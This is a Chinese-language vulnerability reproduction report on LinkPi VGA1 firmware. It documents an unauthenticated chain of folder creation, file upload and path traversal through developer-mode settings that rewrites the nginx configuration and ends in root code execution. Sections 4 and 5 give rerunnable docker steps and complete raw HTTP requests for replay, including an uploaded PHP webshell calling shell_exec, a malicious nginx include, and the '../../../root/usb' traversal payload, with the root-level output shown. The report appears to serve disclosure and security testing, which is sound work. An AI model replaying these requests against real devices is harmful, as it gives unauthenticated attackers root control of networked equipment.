# VULN-relay-devmode-nginxconf-rce —— LinkPi VGA1 20260930 未认证启用开发者模式 + `mk_nginx_dev.sh` 路径穿越改写 nginx 配置 → root RCE（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi VGA1（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:77775c2195743913311279b8b7973c541536174d9eccbbc1b70bfa2b223ac6b2`）
- 组件：`/link/webflex/link/relay.php` → `Link\Ctx\Conf::updateDeveloperConf()`（`link/ctx/conf.php:343-360`）→ `/link/script/shell/mk_nginx_dev.sh` → `/usr/nginx/conf/web.conf`
- 根因：
  - `/link/webflex/link/relay.php` 未鉴权即派发 `Link\Ctx\<class>::<func>`；`Conf::updateDeveloperConf($param)`（conf.php:343-360）把请求 JSON 原样写入 `/link/script/config/developer.json`，并在 `enable` 为真时 `exec('/link/script/shell/mk_nginx_dev.sh')`。
  - `mk_nginx_dev.sh` 把 `developer.json.current` 直接拼进路径（`/link/script/project/${active_project}/project.json`、`${web_dir}`、`${nginx_include_path}`），不做 `..` 或路径校验：`current="../../../root/usb/<dir>"` 可逃出 `/link/script/project` 指到攻击者自己的 `/root/usb/<dir>`。
  - `project.json` 的 `nginx.root`/`nginx.includeFile` 被拼成 `include <path>;` 写进生成的 server{} 块（`/usr/nginx/conf/script.conf` → 覆盖 `web.conf` → `nginx -s reload`），攻击者上传的 include 文件因此进入 nginx 配置（可设任意 `fastcgi_param SCRIPT_FILENAME`）。
  - php-fpm 以 root 运行（`-R`）；`GET /<hook>.php` 由注入的 fastcgi location 把 `/root/usb/<dir>/w/<hook>.php` 交给 php-fpm 执行 → root RCE。
- 触发：未认证四段链：`/link/relay.php root/createStorageFolder` 建目录 → `/link/upd/uploadStorage.php` 上传 `project.json` / `hook.php` / `x.conf` → 两次 `/link/relay.php conf/updateDeveloperConf`（先 `enable=false` 落盘 `developer.json` 并恢复 `default.conf`，再 `enable=true` 触发 `mk_nginx_dev.sh`）→ `GET /<hook>.php`。
- 可观察现象（实测）：
  - 对照：`GET /dashboard.php` 302 登录；`GET /<hook>.php` 触发前 404。
  - 未认证 `relay root/createStorageFolder` 与 `/link/upd/uploadStorage.php` 在 `/root/usb/<dir>/{project.json,w/hook.php,n/x.conf}` 落地（均 200 `success`）。
  - `conf/updateDeveloperConf` 两次调用均返回 200 `保存成功`；只写 `developer.json`（`enable=false`）时 `GET /<hook>.php` 仍 404（对照）；`enable=true` 后 `mk_nginx_dev.sh` 生成 `script.conf` 覆盖 `web.conf` 并 `nginx -s reload`（本轮容器内 nginx comm=nginx，见 §3）。
  - 触发后 `GET /<hook>.php` 返回 `DEVMODE_<nonce>|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)`；vendor `/login.php` 变为 404（`web.conf` 已被 `script.conf` 覆盖）。
  - 写入的 `/usr/nginx/conf/script.conf` 中 `root /link/script/project/../../../root/usb/<dir>/w;` 与 `include /link/script/project/../../../root/usb/<dir>/n/x.conf;` 可见（容器内文件，非 HTTP 判据）。
- 证据：`evidence/VULN-relay-devmode-nginxconf-rce.pcap`（172 帧，sha256 `8429c03600bd2baba107d439a7d34d5695a84adbb8d3d04d256d6dc574a92733`）、`poc/VULN-relay-devmode-nginxconf-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：出厂默认（`/link/webflex/link/relay.php` 无会话检查；php-fpm 以 root 运行；`/root/usb` 与 `/link/script/shell/mk_nginx_dev.sh`、`/link/script/project` 出厂即存在）。触发条件：能访问 Web 端口 80；全链路无需任何凭据/会话。
- 容器复现的前置（见 §3「本轮改动」）：`mk_nginx_dev.sh` 用 `procExists nginx`（`ps -eo comm`）决定 reload 还是另起 nginx；容器入口用 qemu-arm-static 启动 vendor nginx，comm 为 `qemu-arm-static`。真机上 nginx 原生运行（comm=nginx），因此本轮用 `docker exec` 把同一个 vendor nginx 二进制改为直接执行（本机 arm64 内核 binfmt_misc 执行 ARM32），不改镜像与厂商文件，之后走真机路径。
- 源码同源：VGA1 的 `/link/webflex`（499 文件）与 `/usr/nginx/conf`（24 文件）与 ENC1 20260930 / C3531DV200 20260930 逐字节一致（`relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`）；`/link/script/shell/mk_nginx_dev.sh`、`conf.php`（343-360）在 VGA1 rootfs 中同样存在。同芯片 SS524V100 的 UVC2 / DP01 / REC1 20260930 交付已实测同一条链（PASS）。
- 与已交付条目的关系：`CVE-2026-155911` 与 `VULN-relay-ctx-cmdinj-multi` 是同一未认证 relay 派发器下各方法的 `exec` 命令注入；本条不是命令注入（参数不经 shell），而是 `updateDeveloperConf` 把请求数据写进 `developer.json`、`mk_nginx_dev.sh` 以 `current` 作路径组件（路径穿越）读取攻击者上传的 `project.json`，把攻击者 include 文件写进 nginx server 配置 → 注入 fastcgi location → 执行上传的 PHP。与 `VULN-relay-updaterecordfilesname-traversal-rce`（目录 rename 到 webroot）也不同。
- 辅助步骤 `createStorageFolder` / `uploadStorage.php` 本身只写 `/root/usb`（拒绝 `..`），不单独构成越界；它们是本链的落盘原语。
- 附加影响：`web.conf` 被 `script.conf` 覆盖后 vendor Web UI（/link/webflex）不再提供，直至还原（再调 `updateDeveloperConf` `enable=false` 或重启）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-vga1-20260930.zip`（234,660,420 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-vga1-20260930.zip`，
  Last-Modified Thu, 29 Oct 2026 08:32:54 GMT）
  - zip sha256：`e3914a821e56a468ccffafce7da6acae6bda90a7795881543c34b8511fe8b1e3`
  - zip 内：`rootfs.ext4`（462,552,336 字节，**Android sparse v1.0**，sha256 `6e629fff14a456eb4b2c97ef7440843eccfca9c484cf816ec444fd4b009d75f4`）、
    `record.ext4`（104,797,676 字节，**Android sparse v1.0**，sha256 `3e2e2b8bd76c19cc75bcf25b5643d9c8685adb18159fb4201ff854017d9b998d`）、
    `kernel`（4,645,761 字节，sha256 `ba8ce8d95a5493140a17e140fc34bf342b9d081f869a99717c62ce944c58fb17`）、
    `u-boot.bin`（512,662 字节，sha256 `56b9398bc103b4537cbd4451622614f894e0682ff5ac847945bf483ee309296d`）、
    `config`（959 字节）、`logo.bin/jpg`、`lcd.bin`、`led.bin`、`oled_update.bin`、`update.bin/jpg`；
    `config` 的 bootargs 为 `root=/dev/mmcblk0p5 rootfstype=ext4`，`chip=ss524v100`，`gpio=gpio12_5`。
  - 稀疏转原始：`tools/sparse2raw.py unz/rootfs.ext4 unz/rootfs.raw`（block=4096，256000 块 → 1,048,576,000 字节，
    ext4，UUID 57f8f4bc-abf4-655f-bf67-946fc0f9f25b，sha256 `09453b18c7169bf3a4d70c8c2b642dac8bacc4c2ca03036faade69f9d5c8083f`）。
  - 解包：在 `debian:bookworm-slim` 容器内 `debugfs -R "rdump / /out/rootfs" /unz/rootfs.raw`（debugfs 1.47.0，
    root 身份写入，保留 ext4 权限位）；共 3411 个文件。
    注：`var/run/crond.reboot` 在 ext4 中为 mode 000（root 所有），宿主用户无法 stat/打包（docker build 报
    xattr permission denied），仅对这一份 extracted 副本 `chmod 400` 后构建；其余文件未改。
  - Web 文件核对：`/link/webflex`（499 个文件）、`/usr/nginx/conf`（24 个文件）与 ENC1 / C3531DV200 20260930
    逐字节一致；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/ctx/root.php` sha256 `b7dd64c49c2d69f2f4a664abe43a760bc244203b4d2869d189dbc8a0934bfc0f`。
  - 与 ENC1 / C3531DV200 的关系：`/link/webflex` 与 `/usr/nginx/conf` 逐字节一致；`/link/shell` 除 `cron.sh`、
    `init/chip.sh`（芯片初始化）外一致（C3531DV200 里的 3 个 `.swp` 在 VGA1 不存在）；`/link/bin` 24 个文件，
    含 `Monitor`（C3531DV200 无）与 `IT6630`，全部为 ARM32 重新编译；
    BusyBox 为 **v1.31.1**（2022-12-19 05:25:31 PST；ENC1/ENC1V2 为 1.20.2，ENC1V3 为 1.31.1，C3531DV200 为
    1.30.1，AHD01 为 1.34.1）；PHP 8.0.28、nginx 1.22.1 + nginx-http-flv-module 1.2.4 与 ENC1 一致。
- **镜像**：`linkpi-vga1:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:77775c2195743913311279b8b7973c541536174d9eccbbc1b70bfa2b223ac6b2`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样（ARM32 EABI5，glibc 2.29 armhf，`/lib/ld-linux-armhf.so.3`）；
    ARM32 厂商二进制在本 linux/arm64 容器经 binfmt/qemu 执行，厂商 php-fpm、nginx 及每条报告临时拉起的
    daemon 均显式用 `qemu-arm-static` 运行；`/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 厂商 `/etc/profile` 设 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`（rootfs 的 glibc 无 `ld.so.cache`，
    不设则 php-fpm 找不到 `libonig.so.5` 等）；entry.sh 同样 export。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`qemu-arm-static /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `qemu-arm-static /usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测：nginx/1.22.1 + nginx-http-flv-module **1.2.4**、`X-Powered-By: PHP/8.0.28`、BusyBox v1.31.1，
    php-fpm 以 root（`-R`）运行。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200 且带 `<title>LinkPi</title>`；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，9132B，title LinkPi）。
- **与 ENC1 的差异**（迁移对照用）：
  1. 架构/工具链：ARM32 EABI5（glibc 2.29 armhf），ENC1 为 ARM32 uClibc；C3531DV200 为 aarch64 glibc 2.29。
  2. 机型配置：`group.json` `type`=VGA1；`hardware.json` `fac`/`model`=VGA1、`chip`=SS524V100、
     `function.remote`=true、`function.button`=false；`hardware.json` 的 `gpio` 段为 `type=sysfs`、`name=gpio12_5`、
     `mux`=`bspmm 0x10FF0114 0x1001`、`index`=101；`config.json` 35,433 字节。
  3. `/link/bin/Monitor` 存在（`/RPC6`→127.0.0.1:7020），只注册 `remote` 一个对象；JSON-RPC 空指针条目经 `/RPC6`。
  4. BusyBox v1.31.1（与 ENC1V3 相同）→ 影响 `uploadPatch.php` 的 tar 符号链接行为：VGA1 上 tar 拒绝创建
     符号链接（`can't create symlink`）。
  5. 本轮 22 条 VULN 核验结果（20 条从 ENC1 迁移 + 2 条新发现：`VULN-relay-devmode-nginxconf-rce`、`VULN-jsonrpc-null-deref-netmanager-dos`）见 `README.md` 表格。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无镜像改动；容器入口用 qemu-arm-static 启动 vendor nginx（comm=qemu-arm-static），`mk_nginx_dev.sh` 的 `procExists nginx`（`ps -eo comm`）因而不成立；真机 nginx 原生运行（comm=nginx），故用 docker exec 把同一 vendor nginx 二进制直接原生重启（本机 arm64 内核 binfmt_misc 执行 ARM32，二进制未改）。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_vga1_20260930 linkpi-vga1:20260930
PORT=$(docker port linkpi_vga1_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
docker exec linkpi_vga1_20260930 sh -c 'kill $(cat /usr/nginx/logs/nginx.pid) 2>/dev/null; sleep 0.5; rm -f /usr/nginx/logs/nginx.pid; /usr/nginx/sbin/nginx -p /usr/nginx'
# 等 /login.php 返回 200 且容器内 ps -eo comm 含 nginx（vendor nginx 原生运行，comm=nginx）后再运行 PoC
bash $KIT/scripts/repro-verify.sh poc/VULN-relay-devmode-nginxconf-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-relay-devmode-nginxconf-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /hook_024527d2.php` | 404 |  |
| 30 | `POST /link/relay.php` | 200 |  |
| 44 | `POST /link/relay.php` | 200 |  |
| 58 | `POST /link/relay.php` | 200 |  |
| 72 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 86 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 100 | `POST /link/upd/uploadStorage.php` | 200 |  |
| 114 | `POST /link/relay.php` | 200 |  |
| 127 | `GET /hook_024527d2.php` | 404 |  |
| 140 | `POST /link/relay.php` | 200 |  |
| 153 | `GET /hook_024527d2.php` | 200 |  |
| 165 | `GET /login.php` | 404 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-2a8e612da3c1c43516fba2f1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=dcfe08c152542e8a5edc8b7233c65c7b; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /hook_<hex>.php` → 404

```http
GET /hook_024527d2.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-2a8e612da3c1c43516fba2f1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 3 步：准备：未认证 `POST /link/relay.php` → `root/createStorageFolder` 建 `/root/usb/dm_<hex>`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 79
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-2a8e612da3c1c43516fba2f1
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "", "name": "dm_f0c95634"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=5dfad48567be6258e85ba15edb79c798; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 4 步：准备：同上建子目录 `w`（再建 `n`，略）

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 80
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-2a8e612da3c1c43516fba2f1
Connection: close

{"url": "root/createStorageFolder", "data": {"dir": "dm_f0c95634", "name": "w"}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=bf64ac8c94db4d5de639f84359b639d3; path=/

{
    "data": "",
    "status": "success",
    "msg": "创建成功"
}
```

### 第 5 步：准备：未认证 `POST /link/upd/uploadStorage.php` 上传 `project.json`（multipart 原文，`config.root=c`、`web.root=w`、`nginx.root=n`、`nginx.includeFile=x.conf`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 420
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobe73d8534b745b5f74
X-Repro-Nonce: RV-2a8e612da3c1c43516fba2f1
Connection: close

------vulprobe73d8534b745b5f74
Content-Disposition: form-data; name="path"

dm_f0c95634
------vulprobe73d8534b745b5f74
Content-Disposition: form-data; name="file"; filename="project.json"
Content-Type: application/octet-stream

{"projectName": "dmprobe", "config": {"root": "c"}, "web": {"root": "w", "entryPage": "index.php"}, "nginx": {"root": "n", "includeFile": "x.conf"}}
------vulprobe73d8534b745b5f74--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=4210fb7cc0938e958fcc677c319248a0; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 6 步：准备：上传 `hook_<hex>.php`（回显 `DEVMODE_<nonce>` 与 `id`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 384
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobe703f8e883d586849
X-Repro-Nonce: RV-2a8e612da3c1c43516fba2f1
Connection: close

------vulprobe703f8e883d586849
Content-Disposition: form-data; name="path"

dm_f0c95634/w
------vulprobe703f8e883d586849
Content-Disposition: form-data; name="file"; filename="hook_024527d2.php"
Content-Type: application/octet-stream

<?php echo "DEVMODE_RV-2a8e612da3c1c43516fba2f1|REMOTE=".$_SERVER["REMOTE_ADDR"]."|".shell_exec("id"); ?>
------vulprobe703f8e883d586849--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=3706021b79e2adcd1c7bf2ce63059926; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 7 步：准备：上传 `x.conf`（nginx include：`location = /hook_<hex>.php` + `fastcgi_param SCRIPT_FILENAME /root/usb/dm_<hex>/w/hook_<hex>.php`）

```http
POST /link/upd/uploadStorage.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 789
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vulprobe8afc1c6f4dd4f587
X-Repro-Nonce: RV-2a8e612da3c1c43516fba2f1
Connection: close

------vulprobe8afc1c6f4dd4f587
Content-Disposition: form-data; name="path"

dm_f0c95634/n
------vulprobe8afc1c6f4dd4f587
Content-Disposition: form-data; name="file"; filename="x.conf"
Content-Type: application/octet-stream

location = /hook_024527d2.php {
    fastcgi_pass 127.0.0.1:9000;
    fastcgi_param SCRIPT_FILENAME /root/usb/dm_f0c95634/w/hook_024527d2.php;
    fastcgi_param REQUEST_METHOD $request_method;
    fastcgi_param QUERY_STRING $query_string;
    fastcgi_param CONTENT_TYPE $content_type;
    fastcgi_param CONTENT_LENGTH $content_length;
    fastcgi_param REQUEST_URI $request_uri;
    fastcgi_param SERVER_PROTOCOL $server_protocol;
    fastcgi_param GATEWAY_INTERFACE CGI/1.1;
    fastcgi_param REMOTE_ADDR $remote_addr;
}

------vulprobe8afc1c6f4dd4f587--
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=a3716fd93a40bca4531149705d443f9d; path=/

{
    "data": "",
    "status": "success",
    "msg": "上传成功"
}
```

### 第 8 步：触发 1：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=false`：把 `current=../../../root/usb/dm_<hex>` 写进 `/link/script/config/developer.json`

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 106
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-2a8e612da3c1c43516fba2f1
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_f0c95634", "enable": false}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=39b509b7014f41ecd25371c2302b17dd; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 9 步：对照：只写 `developer.json` 后 `GET /hook_<hex>.php` 仍 404

```http
GET /hook_024527d2.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-2a8e612da3c1c43516fba2f1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

### 第 10 步：触发 2：未认证 `POST /link/relay.php` → `conf/updateDeveloperConf` `enable=true`：`mk_nginx_dev.sh` 以 `current` 为路径组件读 `/root/usb/dm_<hex>/project.json`，把 `include .../n/x.conf` 写进 `script.conf`→覆盖 `web.conf` 并 reload nginx

```http
POST /link/relay.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 105
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-2a8e612da3c1c43516fba2f1
Connection: close

{"url": "conf/updateDeveloperConf", "data": {"current": "../../../root/usb/dm_f0c95634", "enable": true}}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=883094ef00663b306c537777fcd875fd; path=/

{
    "data": "",
    "status": "success",
    "msg": "保存成功"
}
```

### 第 11 步：读回：`GET /hook_<hex>.php` → 200，`DEVMODE_<nonce>|REMOTE=…|uid=0(root)…`（注入的 fastcgi location 执行上传的 PHP）

```http
GET /hook_024527d2.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-2a8e612da3c1c43516fba2f1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

DEVMODE_RV-2a8e612da3c1c43516fba2f1|REMOTE=192.168.65.1|uid=0(root) gid=0(root) groups=0(root)
```

### 第 12 步：对照：触发后 `GET /login.php` 不再是 200（vendor `web.conf` 已被 `script.conf` 覆盖）

```http
GET /login.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-2a8e612da3c1c43516fba2f1
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html; charset=UTF-8

File not found.
```

## 5. 判定依据（证据）

- `evidence/VULN-relay-devmode-nginxconf-rce.pcap`：**172 帧**；sha256 `8429c03600bd2baba107d439a7d34d5695a84adbb8d3d04d256d6dc574a92733`
- nonce：`RV-2a8e612da3c1c43516fba2f1`（MANIFEST 同名；PCAP 原始字节出现 **15** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 58040`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php -> 302 login.php (UI is session gated): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /hook_024527d2.php -> 404 before trigger: HTTP 404` |
| PASS | `setup: relay root/createStorageFolder created /root/usb/dm_f0c95634/{w,n} unauthenticated: HTTP 200 /dm_f0c95634:success,dm_f0c95634/w:success,dm_f0c95634/n:success` |
| PASS | `setup: /link/upd/uploadStorage.php stored project.json + hook php + nginx include conf: HTTP 200 dm_f0c95634/project.json:success,dm_f0c95634/w/hook_024527d2.php:success,dm_f0c95634/n/x.conf:success` |
| PASS | `trigger-1: relay conf/updateDeveloperConf persisted developer.json (enable=false): HTTP 200 status='success' msg='保存成功'` |
| PASS | `control: GET /hook_024527d2.php still 404 after developer.json write (enable=false): HTTP 404` |
| PASS | `trigger-2: relay conf/updateDeveloperConf enable=true ran mk_nginx_dev.sh: HTTP 200 status='success' msg='保存成功'` |
| PASS | `readback: GET /hook_024527d2.php -> 200, uploaded PHP executed as root via injected nginx fastcgi location: HTTP 200 body[:120]='DEVMODE_RV-2a8e612da3c1c43516fba2f1/REMOTE=192.168.65.1/uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `control: GET /login.php after trigger -> no longer 200 (vendor web.conf replaced): HTTP 404` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启后 `web.conf` 是否被 `mk_nginx_dev.sh` 重新生成/保留。
- `project.json` 其它字段（`web.port` 改监听端口、`config.root` 指向别处）的进一步影响未逐项评估。
- `developer.json.current` 指向非 /root/usb 目录（不依赖上传）的利用变体未测。
- 真机上通过网页 UI 打开开发者模式后 `developer.json` 的持久化与重启行为。
- **扩展检索**：本轮是多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同芯片 SS524V100 同根因交付（PASS 实现）：`/Users/xuan/SEC/chat/linkpi_uvc2_20260930/REPORT-VULN-relay-devmode-nginxconf-rce.md`、`/Users/xuan/SEC/chat/linkpi_dp01_20260930/REPORT-VULN-relay-devmode-nginxconf-rce.md`、`/Users/xuan/SEC/chat/linkpi_rec1_20260930/REPORT-VULN-relay-devmode-nginxconf-rce.md`
- 固件内文件：`/link/webflex/link/ctx/conf.php`（343-360）、`/link/script/shell/mk_nginx_dev.sh`、`/link/webflex/link/upd/uploadStorage.php`、`/link/webflex/link/ctx/root.php`（`createStorageFolder`）
- 同入口的其它 `Link\Ctx` 缺陷（本交付内）：`VULN-relay-ctx-cmdinj-multi`、`VULN-relay-updaterecordfilesname-traversal-rce`、`VULN-relay-renamestorage-oldname-traversal`。
